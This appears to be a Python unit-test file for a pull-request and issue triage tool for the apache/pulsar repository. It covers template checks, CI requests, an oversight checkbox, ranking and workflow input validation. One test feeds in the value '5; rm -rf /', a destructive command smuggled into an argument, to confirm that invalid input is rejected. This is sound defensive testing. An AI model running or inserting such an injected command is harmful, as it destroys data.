        self.assertEqual(p["labels_add"], [L["maintainer"]])
        # The judge's word is enough as well, but not on what the hard signal knows to be public.
        self.assertEqual(self.plan(pr(), {"security_sensitive": True})["state"], "maintainer")
        upgrade = pr(title="[fix][sec] Upgrade Netty to 4.2.22 to address CVE-2026-1111", body=GOOD_BODY + "Fixes a vulnerability.")
        self.assertEqual(self.plan(upgrade, {"security_sensitive": True})["state"], "passed")
        # The flag does not apply to committers with write access.
        own = self.plan(pr(title="[fix][broker] Fix an authentication bypass", author=author(is_committer=True)), None)
        self.assertEqual((own["rank_only"], own["proposals"], own["state"]), (True, [], None))

    def test_template_and_title_and_fork_ci(self):
        p = self.plan(pr(title="Fix stuff", body="fixes the bug", fork_ci=[
            {"url": "https://github.com/alice/pulsar/pull/9", "kind": "pull", "exists": False, "error": "not found"}]))
        self.assertEqual(sorted(r["code"] for r in p["requests"]), ["accountability", "fork-ci-missing", "template", "title"])
        # Bold lines work as headings, and the title message names the valid components.
        bold = GOOD_BODY.replace("### Motivation", "**Motivation**").replace("### Modifications", "**Modifications:**")
        self.assertEqual(self.plan(pr(body=bold))["requests"], [])
        self.assertIn("`broker`", self.plan(pr(title="[fix][common] x"))["requests"][0]["problem"])
        # A large change whose CI has not passed on the head: Personal CI.
        few = {"state": "SUCCESS", "total": 3, "failed": [], "cancelled": 0, "pending": 0}
        big = self.plan(pr(additions=900, ci=few))
        self.assertEqual([r["code"] for r in big["requests"]], ["personal-ci"])
        run = {"url": "u", "kind": "pull", "exists": True, "conclusion": "success", "for_this_head": True}
        self.assertEqual(self.plan(pr(additions=900, ci=few, fork_ci=[run]))["state"], "passed")
        # A run for an earlier commit, or one where everything was skipped, is not evidence.
        stale = self.plan(pr(additions=900, ci=few, fork_ci=[{**run, "for_this_head": False}]))
        self.assertIn("earlier commit", stale["requests"][0]["why"])
        self.assertEqual(self.plan(pr(additions=900, ci=few, fork_ci=[{**run, "conclusion": "none"}]))["state"], "waiting")
        # The template's "Personal CI" heading is not a claim: failing CI still gets the request.
        failing = self.plan(pr(ci_state="FAILURE", body=GOOD_BODY + "\n### Personal CI\n\n- Fork PR:\n"))
        self.assertEqual([r["code"] for r in failing["requests"]], ["personal-ci"])
        # Not asked for when the project's CI already passed in full, when only a cancelled run makes the rollup
        # red, or once a committer approved.
        green = {"state": "SUCCESS", "total": 44, "failed": [], "cancelled": 0, "pending": 0}
        cancelled = {"state": "FAILURE", "total": 45, "failed": [], "cancelled": 1, "pending": 0}
        approval = [comment("dave", "", state="APPROVED", is_committer=True)]
        self.assertEqual(self.plan(pr(additions=900, ci=green))["requests"], [])
        self.assertEqual(self.plan(pr(ci_state="FAILURE", ci=cancelled))["requests"], [])
        self.assertEqual(self.plan(pr(additions=900, ci=few, reviews=approval))["requests"], [])
        # ... and an approved PR is not nagged about its description either.
        self.assertEqual(self.plan(pr(body="fixes the bug", reviews=approval))["requests"], [])
    def test_oversight_checkbox(self):
        box = "\n### Human oversight\n\n- [{}] I have reviewed and verified this change myself, I will answer the review " \
              "feedback personally, and I take responsibility for the change.\n- [{}] AI tooling assisted on this change. Tool / model: X\n"
        self.assertEqual(S.oversight_box(GOOD_BODY), {"state": "missing", "ai_disclosed": False})
        self.assertEqual(S.oversight_box(GOOD_BODY + box.format(" ", "x")), {"state": "unticked", "ai_disclosed": True})
        self.assertEqual(S.oversight_box(GOOD_BODY + box.format("X", " ")), {"state": "ticked", "ai_disclosed": False})
        # Inside an HTML comment it is not said.
        self.assertEqual(S.oversight_box("<!--" + box.format("x", "x") + "-->")["state"], "missing")

        def plan(item, verdict=None, since=None):
            return decide.decide(item, {**copy.deepcopy(CFG), "oversight_checkbox_since": since or ago(30)}, verdict)
        # Off by default, and not for pull requests opened before the template had the checkbox.
        self.assertEqual(self.plan(pr())["requests"], [])
        self.assertEqual(plan(pr(), since=ago(1))["requests"], [])
        # Expected and not there, or not ticked: asked for, without the flag.
        p = plan(pr())
        self.assertEqual((p["requests"], p["flags"], p["state"]), ([{"code": "oversight-box", "state": "missing"}], [], "waiting"))
        self.assertIn("add that section to the description and tick the confirmation", p["comment"])
        p = plan(pr(body=GOOD_BODY + box.format(" ", " ")))
        self.assertEqual(p["requests"], [{"code": "oversight-box", "state": "unticked"}])
        self.assertIn("is not ticked", p["comment"])
        # Ticked: nothing to ask. The AI disclosure is a note and never a request.
        p = plan(pr(body=GOOD_BODY + box.format("x", "x")))
        self.assertEqual((p["requests"], p["state"]), ([], "passed"))
        self.assertTrue(any("AI tooling assisted" in n for n in p["notes"]))
        # Next to the account signals it is one more reason of the reminder, not a second request ...
        spread = author(profile={**author()["profile"], "repos_with_prs": 69})
        p = plan(pr(author=spread))
        self.assertEqual([r["code"] for r in p["requests"]], ["accountability"])
        self.assertIn("is not in the description", p["requests"][0]["reasons"][-1])
        # ... and a ticked box is not the confirmation in the author's own words.
        p = plan(pr(author=spread, body=GOOD_BODY + box.format("x", " ")))
        self.assertEqual(([r["code"] for r in p["requests"]], p["flags"]), (["accountability"], ["accountability"]))
        # Not asked of committers and bypass users, and not after a committer approved.
        self.assertEqual(plan(pr(author=author(is_committer=True, permission="write")))["requests"], [])
        self.assertEqual(plan(pr(author=author(bypass_user=True)))["requests"], [])
        self.assertEqual(plan(pr(reviews=[comment("dave", "", state="APPROVED", is_committer=True)]))["requests"], [])

    def test_committer_pr_is_only_ranked(self):
        committer = author(is_committer=True, permission="write", profile={**author()["profile"], "repos_with_prs": 69})
        p = self.plan(pr(author=committer, title="no prefix", body="no template", labels=[L["priority_low"], L["retriage"]]),
                      {"low_effort": "strong", "low_effort_quote": "no template"})
        self.assertEqual((p["skip"], p["state"], p["requests"], p["flags"], p["comment"]), (None, None, [], [], None))
        self.assertEqual((p["priority"], p["labels_add"]), ("low", []))
        self.assertEqual(set(p["labels_remove"]), {L["retriage"]})
        # Labels from a run that took the committer for a contributor are cleaned up, and so is its review.
        p = self.plan(pr(author=committer, labels=[L["waiting"], L["accountability"]], bot_blocking_reviews=[3]))
        self.assertEqual((set(p["labels_remove"]), p["dismiss_reviews"]), ({L["waiting"], L["accountability"]}, [3]))
        issue = {"kind": "issue", "state": "OPEN", "author": committer}
        self.assertEqual(decide.skip_reason(issue), "author is a committer")

    def test_regression_fix_ranks_higher(self):
        self.assertEqual(S.regression_refs(["This is a regression from #25240.", "Since #25240 adds fail", "see #5 for context"]), [25240])
        self.assertEqual(S.regression_refs(["caused by https://github.com/apache/pulsar/pull/777"]), [777])
        self.assertEqual(S.regression_refs(["caused by https://github.com/other/repo/pull/777", "Regression tests for the feature in #42",
                                            "introduced in #9"], exclude={9}), [])
        blamed = [{"number": 25240, "author": "carol"}]
        base = self.plan(pr())["score"]
        # Someone else's regression, not a committer: no boost.
        other = self.plan(pr(regression_prs=blamed))
        self.assertEqual(other["score"], base)
        self.assertIn("no boost", other["notes"][0])
        # The author of the PR that caused it.
        self.assertEqual(self.plan(pr(regression_prs=[{"number": 25240, "author": "alice"}]))["score"], base + 2)
        # A committer.
        committer = author(is_committer=True, permission="write")
        plain = self.plan(pr(author=committer))
        fix = self.plan(pr(author=committer, regression_prs=blamed))
        self.assertEqual((plain["priority"], fix["priority"], fix["score"] - plain["score"]), ("medium", "high", 2))

    def test_value(self):
        text = "We run six production clusters on 4.0.14 and saw this delay daily."
        mine = issue_ref(author="alice", body=text)
        claim = {"real_user": "strong", "real_user_quote": "six production clusters on 4.0.14"}
        p = self.plan(pr(linked_issues=[mine]), claim)
        self.assertEqual((p["value"], p["priority"]), (["from_user"], "high"))
        self.assertIn(L["from_user"], p["labels_add"])
        # The label needs the author's own words: a quote from somebody else's issue, or none, gives nothing.
        for item in (pr(linked_issues=[issue_ref(body=text)]), pr()):
            self.assertEqual(self.plan(item, claim)["value"], [])
        self.assertEqual(self.plan(pr(linked_issues=[mine]), {"real_user": "strong", "real_user_quote": ""})["value"], [])

    def test_lane_says_whose_turn_it_is(self):
        approval = [comment("dave", "", state="APPROVED", is_committer=True)]
        green = {"state": "SUCCESS", "total": 44, "failed": [], "cancelled": 0, "pending": 0}
        few = {**green, "total": 3}
        red = {"state": "FAILURE", "total": 44, "failed": ["Build / unit tests"], "cancelled": 0, "pending": 0}
        lane = lambda **kw: self.plan(pr(**kw))["lane"]  # noqa: E731
        self.assertEqual(lane(ci=green), "needs-first-review")
        self.assertEqual(lane(ci=green, comments=[comment("dave", "looking", is_committer=True)]), "needs-review")
        self.assertEqual(lane(ci=green, reviews=approval), "ready-to-merge")
        self.assertEqual(lane(ci=few, reviews=approval), "approved")
        self.assertEqual(lane(ci=green, reviews=approval, mergeable="CONFLICTING"), "needs-author")
        self.assertEqual(lane(ci=red, reviews=approval), "needs-author")
        asks = approval + [comment("erin", "no", state="CHANGES_REQUESTED", created_at=ago(0.5))]
        self.assertEqual(lane(ci=green, reviews=asks), "needs-author")
        # The author pushed or wrote after the request: it is the reviewer's turn again.
        self.assertEqual(lane(ci=green, reviews=asks, last_commit_at=ago(0.1)), "needs-review")
        self.assertEqual(lane(ci=green, reviews=asks, comments=[comment("alice", "done", created_at=ago(0.2))]), "needs-review")
        # Only the flaky suite fails: a rerun, not the author, is what is needed.
        flaky = {"state": "FAILURE", "total": 44, "failed": ["Flaky tests suite", "Pulsar CI checks completed"], "cancelled": 0, "pending": 0}
        self.assertEqual(lane(ci=flaky, reviews=approval), "approved")
        # A leftover thread does not hold up an approved PR.
        old = [{"is_resolved": False, "is_outdated": False, "comments": [comment("carol", "Why?", created_at=ago(9))]}]
        self.assertEqual(lane(ci=green, reviews=approval, review_threads=[{**old[0], "is_outdated": True}]), "ready-to-merge")
        # ... but an open conversation on the current code, or a push after the approval, leaves it one step short.
        p = self.plan(pr(ci=green, reviews=approval, review_threads=old))
        self.assertEqual((p["lane"], p["lane_why"][1]), ("approved", "1 unresolved conversation(s)"))
        on = lambda sha: [{**approval[0], "commit": sha}]  # noqa: E731
        self.assertEqual(lane(ci=green, reviews=on("aaa"), head_sha="bbb"), "approved")
        self.assertEqual(lane(ci=green, reviews=on("bbb"), head_sha="bbb"), "ready-to-merge")
        # GitHub's own word that it can be merged settles a roll-up that an old cancelled run still colours.
        cancelled = {"state": "FAILURE", "total": 45, "failed": [], "cancelled": 1, "pending": 0}
        self.assertEqual(lane(ci=cancelled, reviews=approval, merge_state="CLEAN"), "ready-to-merge")
        # A reviewer's question that closes the conversation is the author's to answer.
        asks = [comment("dave", "What is this benchmark meant to answer?", state="COMMENTED", is_committer=True, created_at=ago(9))]
        self.assertEqual(lane(ci=green, reviews=asks, last_commit_at=ago(20)), "needs-author")
        self.assertEqual(lane(ci=green, reviews=asks, last_commit_at=ago(2)), "needs-review")
        # A PIP keeps its lane and says where the document stands.
        # A later approval by the same reviewer replaces their change request.
        again = [comment("dave", "no", state="CHANGES_REQUESTED", is_committer=True, created_at=ago(3)),
                 comment("dave", "", state="APPROVED", is_committer=True, created_at=ago(1))]
        self.assertEqual(lane(ci=green, reviews=again), "ready-to-merge")
        # A PIP document is not ranked: it is decided on the mailing list.
        pip = self.plan(pr(files=[{"path": "pip/pip-500.md", "status": "added", "additions": 90, "deletions": 0, "patch": ""}]))
        self.assertEqual((pip["lane"], pip["priority"]), ("pip", None))
        self.assertFalse(any(x.startswith("triage/priority") for x in pip["labels_add"]))
        # The lane is there for committers' PRs too.
        self.assertEqual(self.plan(pr(author=author(is_committer=True), ci=green, reviews=approval))["lane"], "ready-to-merge")

    def test_ranking(self):
        committer = author(is_committer=True, permission="write")
        score = lambda **kw: self.plan(pr(author=committer, **kw))["score"]  # noqa: E731
        base = score()  # committer + bug fix
        self.assertEqual(base, 2)
        self.assertEqual(score(title="[improve][broker] x"), base - 1)
        # A maintainer's own marks outrank everything the tool infers.
        self.assertEqual(score(labels=["release/4.0.15"]), base + 2)
        self.assertEqual(score(labels=["triage/lhotari/important"]), base + 2)
        self.assertEqual(score(milestone="5.1.0"), base + 1)
        # Readiness and waiting.
        approval = [comment("dave", "", state="APPROVED", is_committer=True)]
        self.assertEqual(score(reviews=approval), base + 2)  # approved, and ready to merge
        # An approved PR that only needs a rebase is not pushed down for waiting.
        self.assertEqual(score(reviews=approval, mergeable="CONFLICTING"), base + 1)
        self.assertEqual(score(mergeable="CONFLICTING"), base - 1)
        self.assertEqual(score(created_at=ago(30)), base + 1)
        # An own issue counts for a contributor, who is likely a user who ran into it; a committer files issues as notes.
        own = [issue_ref(author="alice", labels=[])]
        self.assertEqual(score(linked_issues=own), base)
        # The PR's own type decides what it is, not the label of the issue it mentions.
        self.assertEqual(score(title="[improve][broker] x", linked_issues=[issue_ref(labels=["type/bug"])]), base - 1)
        self.assertEqual(self.plan(pr(linked_issues=own))["score"] - self.plan(pr())["score"], 2)
        # A test-only change does not reach high, whatever else it has.
        tests = [{"path": "pulsar-broker/src/test/java/ATest.java", "status": "modified", "additions": 9, "deletions": 1, "patch": ""}]
        flaky = self.plan(pr(author=committer, files=tests, labels=["release/4.0.15"], reviews=approval, linked_issues=own))
        self.assertEqual((flaky["priority"], flaky["score"]), ("medium", 3))
        self.assertIn("capped", flaky["why"][-1])

    def test_committer_already_asked(self):
        asked = [comment("dave", "Are you a bot? Please follow the community rules.", is_committer=True, created_at=ago(4))]
        spread = author(profile={**author()["profile"], "repos_with_prs": 69})
        # The tool does not repeat what a committer said in their own words; the flag makes it findable.
        for a in (spread, author(merged_prs=9)):
            p = self.plan(pr(author=a, comments=asked))
            self.assertEqual((p["requests"], p["comment"], p["flags"], p["state"]), ([], None, ["accountability"], "waiting"))
            self.assertIn("no reply yet", p["notes"][0])
        answered = self.plan(pr(author=spread, comments=asked + [comment("alice", "No, I wrote and tested it myself.", created_at=ago(2))]))
        # A reply that nobody read is not a confirmation: with the account rules tripped, the flag stays.
        self.assertIn("the reply was not judged", answered["notes"][0])
        self.assertEqual((answered["flags"], answered["comment"]), (["accountability"], None))
        plain = self.plan(pr(comments=asked + [comment("alice", "No, I wrote and tested it myself.", created_at=ago(2))]))
        self.assertEqual(plain["flags"], [])
        # With the judge, the reply has to answer the question, in the author's words.
        replied = pr(author=spread, comments=asked + [comment("alice", "No, I wrote and tested it myself with BrokerServiceTest.", created_at=ago(2))])
        self.assertIn("oversight", decide.questions(replied, decide.compute_signals(replied, CFG)))
        yes = self.plan(replied, {"confirmed_oversight": True, "oversight_quote": "I wrote and tested it myself with BrokerServiceTest"})
        self.assertEqual((yes["state"], yes["flags"]), ("passed", []))
        no = self.plan(replied, {})
        self.assertEqual((no["state"], no["flags"], no["lane"]), ("waiting", ["accountability"], "needs-author"))
        self.assertIn("did not answer", no["notes"][0])
        # A title or description problem that a committer already named is not repeated either.
        named = self.plan(pr(title="[fix][common] x", comments=[comment("dave", "Please fix the PR title: use [fix][monitor].", is_committer=True)]))
        self.assertEqual((named["requests"], named["comment"]), ([], None))
        # A committer who pointed to Personal CI is not echoed either.
        few = {"state": "SUCCESS", "total": 3, "failed": [], "cancelled": 0, "pending": 0}
        told = [comment("dave", "Please run Personal CI in your fork first.", is_committer=True)]
        self.assertEqual(self.plan(pr(additions=900, ci=few, comments=told))["requests"], [])
        self.assertGreater(answered["score"], self.plan(pr(author=spread, comments=asked))["score"])
        # Somebody who is not a committer asking the same is not that signal.
        self.assertEqual(self.plan(pr(comments=[comment("carol", "Are you a bot?")]))["flags"], [])

    def test_fresh_sample_findings(self):
        green = {"state": "SUCCESS", "total": 44, "failed": [], "cancelled": 0, "pending": 0}
        approval = [comment("dave", "", state="APPROVED", is_committer=True, created_at=ago(5))]
        owned = [issue_ref(willing_to_submit_pr=True)]
        # An owned issue, no agreement: the author is told, and a maintainer decides about closing while closing is
        # not enforced. An approval changes nothing.
        for reviews in ([], approval):
            p = self.plan(pr(linked_issues=owned, ci=green, reviews=reviews), {})
            self.assertEqual(([r["code"] for r in p["requests"]], p["lane"]), (["duplicate-author-willing"], "needs-maintainer"))
        # A PIP document: no effort question, and its review threads are not turned into a public request.
        pip = dict(files=[{"path": "pip/pip-500.md", "status": "added", "additions": 90, "deletions": 0, "patch": ""}],
                   review_threads=[{"is_resolved": False, "is_outdated": False, "comments": [comment("carol", "Why not reuse X?", created_at=ago(9))]}])
        self.assertEqual(decide.questions(pr(**pip), decide.compute_signals(pr(**pip), CFG)), [])
        p = self.plan(pr(**pip))
        self.assertEqual((p["requests"], p["lane"]), ([], "pip"))
        self.assertIn("1 review thread(s) without an answer", p["lane_why"])
        # An approval does not count while someone asks for changes, or when it is only for an earlier head.
        asks = approval + [comment("erin", "regression", state="CHANGES_REQUESTED", is_committer=True, created_at=ago(1))]
        self.assertNotIn("+1 approved by a committer", self.plan(pr(ci=green, reviews=asks))["why"])
        old = [{**approval[0], "commit": "aaa"}]
        self.assertNotIn("+1 approved by a committer", self.plan(pr(ci=green, reviews=old, head_sha="bbb"))["why"])
        # ... but a request for changes that the author answered does not take a later approval away.
        answered = [comment("erin", "regression", state="CHANGES_REQUESTED", is_committer=True, created_at=ago(9))] + approval
        p = self.plan(pr(ci=green, reviews=answered, body="fixes the bug", last_commit_at=ago(6)))
        self.assertEqual((p["requests"], p["lane"]), ([], "needs-review"))
        self.assertIn("+1 approved by a committer", p["why"])
        # A release label that the author put on their own PR is not a maintainer's mark.
        committer = author(is_committer=True)
        events = lambda who: [{"label": "release/4.0.15", "at": ago(1), "actor": who, "added": True}]  # noqa: E731
        mine = self.plan(pr(author=committer, labels=["release/4.0.15"], label_events=events("alice")))
        theirs = self.plan(pr(author=committer, labels=["release/4.0.15"], label_events=events("dave")))
        self.assertEqual(theirs["score"] - mine["score"], 2)
        # First-person operation wording asks the judge about usage; a review heading "Title: ..." is not a title remark.
        self.assertTrue(S.usage_hints("I configured 50 MB/s per partition and observed over 75 MB/s."))
        heading = [comment("dave", "Title: Make tab completion follow the selected mode\nThis finding is fixed.", is_committer=True)]
        self.assertEqual([r["code"] for r in self.plan(pr(title="[fix][shell] x", comments=heading))["requests"]], ["title"])

    def test_not_validated_locally(self):
        said = ["I couldn't run the tests locally (no Gradle toolchain on this machine), so please let CI be the judge on that part.",
                "Gradle is not available here, so this is based on static analysis.",
                "The change was not compiled locally.", "I was unable to build the module on my machine."]
        for text in said:
            self.assertTrue(S.not_validated_locally([text]), text)
        for text in ("The 12 focused tests pass locally.", "> I couldn't run the tests locally\nPlease do.",
                     "The broker could not run the compaction because the ledger was fenced.",
                     "Tests that did not run before now run in the flaky group."):
            self.assertIsNone(S.not_validated_locally([text]), text)
        # Asked for once, in the way a maintainer would: a prerequisite, how to set it up, and the policy.
        p = self.plan(pr(author=author(merged_prs=9), body=GOOD_BODY + said[0]))
        self.assertEqual(([r["code"] for r in p["requests"]], p["state"]), (["local-validation"], "waiting"))
        self.assertIn("./gradlew", p["comment"])
        self.assertNotIn("Gradle toolchain", p["comment"])  # the author's words are not echoed
        # Not after a committer said it, and not after an approval.
        told = [comment("dave", "Please build and run the affected tests locally; `./gradlew` bootstraps it.", is_committer=True)]
        self.assertEqual(self.plan(pr(body=GOOD_BODY + said[0], author=author(merged_prs=9), comments=told))["requests"], [])
        approval = [comment("dave", "", state="APPROVED", is_committer=True)]
        self.assertEqual(self.plan(pr(body=GOOD_BODY + said[0], author=author(merged_prs=9), reviews=approval))["requests"], [])

    def test_fork_pr_without_a_run(self):
        link = {"url": "https://github.com/alice/pulsar/pull/3", "kind": "pull", "exists": True, "for_this_head": True,
                "conclusion": "none", "runs": 0}
        few = {"state": "SUCCESS", "total": 3, "failed": [], "cancelled": 0, "pending": 0}
        old = dict(author=author(merged_prs=9), ci=few, fork_ci=[link], last_commit_at=ago(1))
        p = self.plan(pr(**old))
        self.assertEqual([r["code"] for r in p["requests"]], ["fork-ci-not-run"])
        self.assertIn("no workflow has run", p["comment"])
        # Still said when a committer only pointed to Personal CI; not when a committer said that it did not run.
        pointed = [comment("dave", "Please use Personal CI in your fork.", is_committer=True)]
        self.assertEqual([r["code"] for r in self.plan(pr(**old, comments=pointed))["requests"]], ["fork-ci-not-run"])
        said = [comment("dave", "Your fork PR didn't run CI. Are you a bot?", is_committer=True)]
        self.assertNotIn("fork-ci-not-run", [r["code"] for r in self.plan(pr(**old, comments=said))["requests"]])
        # A fresh push gets time for the run to start; a run that exists is judged by its result.
        self.assertEqual(self.plan(pr(**{**old, "last_commit_at": ago(0.02)}))["requests"], [])
        self.assertEqual(self.plan(pr(**{**old, "fork_ci": [{**link, "runs": 4, "conclusion": "success"}]}))["requests"], [])

    def test_unanswered_threads(self):
        def thread(body, who="carol", days=5, **kw):
            return {"is_resolved": False, "is_outdated": False, "comments": [comment(who, body, created_at=ago(days))], **kw}
        count = lambda threads, **kw: S.unanswered(pr(review_threads=threads, **kw), CFG["thresholds"])["count"]  # noqa: E731
        self.assertEqual(count([thread("Why is this lock needed?")]), 1)
        self.assertEqual(count([thread("Why is this lock needed?", days=1)]), 0)  # give the author time
        self.assertEqual(count([thread("Nit: rename this. Not blocking.")]), 0)
        self.assertEqual(count([thread("Why?", is_resolved=True), thread("thanks", who="alice")]), 0)
        # Outdated code under the comment: the push may be the answer, unless a question is open.
        self.assertEqual(count([thread("Please use a constant here.", is_outdated=True)]), 0)
        self.assertEqual(count([thread("Does this still hold after the rollover?", is_outdated=True)]), 0)
        # The reviewer approved after writing it.
        approved = [comment("carol", "", state="APPROVED", created_at=ago(2))]
        self.assertEqual(count([thread("Why is this lock needed?")], reviews=approved), 0)
        # The request is made for questions and for pushes that ignore a thread, and not after an approval.
        self.assertEqual([r["code"] for r in self.plan(pr(review_threads=[thread("Why is this lock needed?")]))["requests"]], ["unanswered"])
        self.assertEqual(self.plan(pr(review_threads=[thread("Please use a constant here.")], last_commit_at=ago(9)))["requests"], [])
        by_committer = [comment("dave", "", state="APPROVED", is_committer=True)]
        self.assertEqual(self.plan(pr(review_threads=[thread("Why is this lock needed?")], reviews=by_committer))["requests"], [])
    def test_issue(self):
        body = "### Search before reporting\n\n- [X] ok\n\n### User environment\n\n_No response_\n\n### Issue Description\n\nIt breaks badly.\n\n### Reproducing the issue\n\n_No response_\n"
        item = {"kind": "issue", "repo": "apache/pulsar", "number": 5, "url": "u", "title": "[Bug] breaks", "body": body, "state": "OPEN",
                "created_at": ago(1), "updated_at": ago(1), "labels": ["type/bug"], "author": author(), "assignees": [], "comments": [],
                "label_events": [], "previous": None, "incomplete": []}
        p = self.plan(item)
        self.assertEqual(p["state"], "waiting")
        self.assertIn(L["need_info"], p["labels_add"])
        self.assertIn("**User environment**", p["comment"])
        # Completed: need-info goes when this tool added it, and stays when a maintainer did.
        full = body.replace("_No response_", "Pulsar 4.0.3 on k8s; start a consumer, unload the bundle")
        done = {**item, "body": full, "labels": ["type/bug", L["waiting"], L["need_info"]], "previous": {"requests": ["need-info"], "round": 1}}
        self.assertNotIn(L["need_info"], self.plan(done)["labels_remove"])
        self.assertIn(L["need_info"], self.plan({**done, "need_info_by_bot": True})["labels_remove"])
        # An unsure judge cannot ask for the version of a complete report.
        asks = {"needs_info": ["version"], "confidence": "low"}
        self.assertEqual(self.plan({**item, "body": full}, asks)["state"], "passed")
        # A security report is listed without its reason where the output is public.
        sec = self.plan({**item, "title": "RCE vulnerability in the proxy"})
        self.assertTrue(sec["proposals"][0]["private"])



class WorkflowRun(unittest.TestCase):
    def test_inputs_become_arguments(self):
        self.assertEqual(ci_run.command({}), ["run", "--limit", "10", "--no-llm"])
        self.assertEqual(
            ci_run.command({"LIMIT": "3", "ONLY_PR": "27923", "APPLY": "true", "USE_LLM": "true", "LLMAO_KEY": "k"}),
            ["run", "--limit", "3", "--pr", "27923", "--apply"],
        )
        # The judge is used only with a key, and can be switched off.
        self.assertIn("--no-llm", ci_run.command({"USE_LLM": "true"}))
        self.assertIn("--no-llm", ci_run.command({"USE_LLM": "false", "LLMAO_KEY": "k"}))

    def test_invalid_input_fails_instead_of_widening_the_run(self):
        for env in (
            {"ONLY_PR": "https://github.com/apache/pulsar/pull/5"},
            {"ONLY_PR": "5; rm -rf /"},
            {"ONLY_ISSUE": "abc"},
            {"LIMIT": "0"},
            {"APPLY": "yes"},
            {"USE_LLM": "1"},
        ):
            # The message is a workflow command: printed by a test it would become an annotation of the run.
            with self.subTest(env=env), contextlib.redirect_stderr(io.StringIO()) as err, self.assertRaises(SystemExit) as raised:
                ci_run.command(env)
            self.assertIn("::error::", err.getvalue())
            self.assertEqual(raised.exception.code, 2)


if __name__ == "__main__":
    unittest.main()
